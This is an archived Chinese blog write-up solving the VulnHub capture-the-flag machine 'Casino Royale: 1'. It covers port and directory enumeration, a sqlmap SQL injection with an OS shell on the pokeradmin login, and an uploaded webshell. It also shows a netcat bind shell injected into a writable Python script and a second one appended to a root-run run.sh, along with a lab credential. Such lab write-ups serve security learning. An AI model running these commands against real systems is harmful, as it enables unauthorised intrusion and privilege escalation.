---
title: 'Casino Royale: 1'
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/casino
published_at: '2019-02-27'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- vulnhub
summary: '难度： Intermediate 关于： Will you gain your status as a 00 agent? 题目地址：https://www.vulnhub.com/entry/casino-royale-1,287/#
  Flags: 您的目标是获取root和Flag is /root/flag/fla...'
license: 版权归原作者所有
content_hash: sha256:d859c4ee5ec3114dfb03e09213d3b0389b19b8b6ee381a96942ca2080bbd27bd
---

> **原文标题**：Casino Royale: 1
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/casino>
> **发布日期**：2019-02-27 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 难度：[⌗](#难度)

Intermediate

## 关于：[⌗](#关于)

Will you gain your status as a 00 agent?

题目地址：https://www.vulnhub.com/entry/casino-royale-1,287/#

## Flags:[⌗](#flags)

您的目标是获取root和Flag is /root/flag/flag.sh

## Write Up：[⌗](#write-up)

### 0x01 获取root[⌗](#0x01-获取root)

1.通过nmap扫描靶机端口版本，发现存在四个端口：21、25、80、8081
`nmap -sV x.x.x.x`

![](./images/01.webp)

2.我们从80端口入手，首先查看网页的源代码并无发现线索，其次对80端口进行目录爆破找到一个phpmyadmin的登陆页面和一个install
`dirb [url]`

![](./images/02.webp)

3.我们开打install页面出现这样一个界面，点击cliek to start install 后页面报错

![](./images/03.webp)

4.存在install页面说明网站肯定存在这个cms，我们查找相关cms版本信息并获取到源代码且存在一个exp漏洞

![](./images/04.webp)

5.翻开源代码后台路径是`pokeradmin`，并且发现登陆处并且未做sql注入防护

![](./images/05.webp)

6.直接使用sqlmap跑取账户密码后getshell
`sqlmap.py -u 'http://192.168.235.140:80/pokeradmin/' --data='op=adminlogin&username=admin&password=admin' --level=5 --risk=3 --os-shell`

![](./images/06.webp)

![](./images/07.webp)

7.将kali开一个apache把一句话放在/var/www/html中，然后在靶机的shell中运行wget

![](./images/08.webp)

8.打开中国蚁剑或中国菜刀（效果是一样的）配置如下

![](./images/09.webp)

9.getshell后我们先将数据库的账户密码保存下来
`valenka:11archives11!`

![](./images/10.webp)

10.在一段查看后没有发现有价值的信息，查看8081端口，主页面有一个Run Data Collect的按钮，点击后访问到collect.php

![](./images/11.webp)

11.因为我们已经拿到www-data的权限了所以我们可以通过find来查找collect.php，找到8081端口的主目录在/opt/casino-royale/
`find / -name [name]`

![](./images/12.webp)

12.进入8081端口主目录后查看文件权限

![](https://cdn.jsdelivr.net/gh/H1dery/H1dery@master/img/20210303102653.png)

13.查看权限后发现只有`casino-data-collection.py`这个文件我可以修改，cat查看文件内容，python文件打开了`user-data.log`继续查看里面内容与collect.php内容一样

![](./images/13.webp)

14.继续查看`collect.php`，基本了解程序大概的过程和出题人的思路，`collect.php`为root权限只可读所以不能更改但是执行的`casino-data-collection.py`为www-data组所以可以修改，而`casino-data-collection.py`打开了`user-data.log`所以php读到了log的内容，所以我们只要修改python文件即可获取到le的权限
解题思路：在python文件中通过os模块执行系统命令返回nc拿到le权限

![](./images/14.webp)

![](./images/15.webp)

15.修改python后，再在浏览器重新打开页面靶机会开启一个带bash的1111端口，使用攻击机的nc连接,获取到le的权限

![](./images/16.webp)

![](./images/17.webp)

16.但是这是一个半交互式的页面无法切换账户，通过查阅资料可以通过python调用本地shell

```
echo "import pty; pty.spawn('/bin/bash')" > /tmp/asdf.py

python /tmp/asdf.py
```

![](./images/18.webp)

![](./images/19.webp)

17.在获取到le的交互式shell后尝试第九步中valenka的账户密码登录。成功登陆但是先切回le，exit退出
`valenka:11archives11!`

![](./images/20.webp)

18.查看run.sh，并尝试运行`mi6_detect_test`这个程序，发现与run.sh中的内容相同，我猜测`mi6_detect_test`就是将run.sh运行

![](./images/21.webp)

![](./images/22.webp)

18.`mi6_detect_test`为root所以我们通过echo命令把后门写入run.sh在运行mi6既可获取到root权限
`echo "nc -lvvp 1234 -t -e /bin/bash" >> run.sh`

![](./images/23.webp)

![](./images/24.webp)

19.成功监听端口，攻击机nc连接靶机，并getflag

![](./images/25.webp)

难点总结：
1.python半交互式切换到全交互式
2.mi6_detect_test和run.sh程序的关联
3.理清这几个程序之间的关系
4.无法通过内核漏洞提权
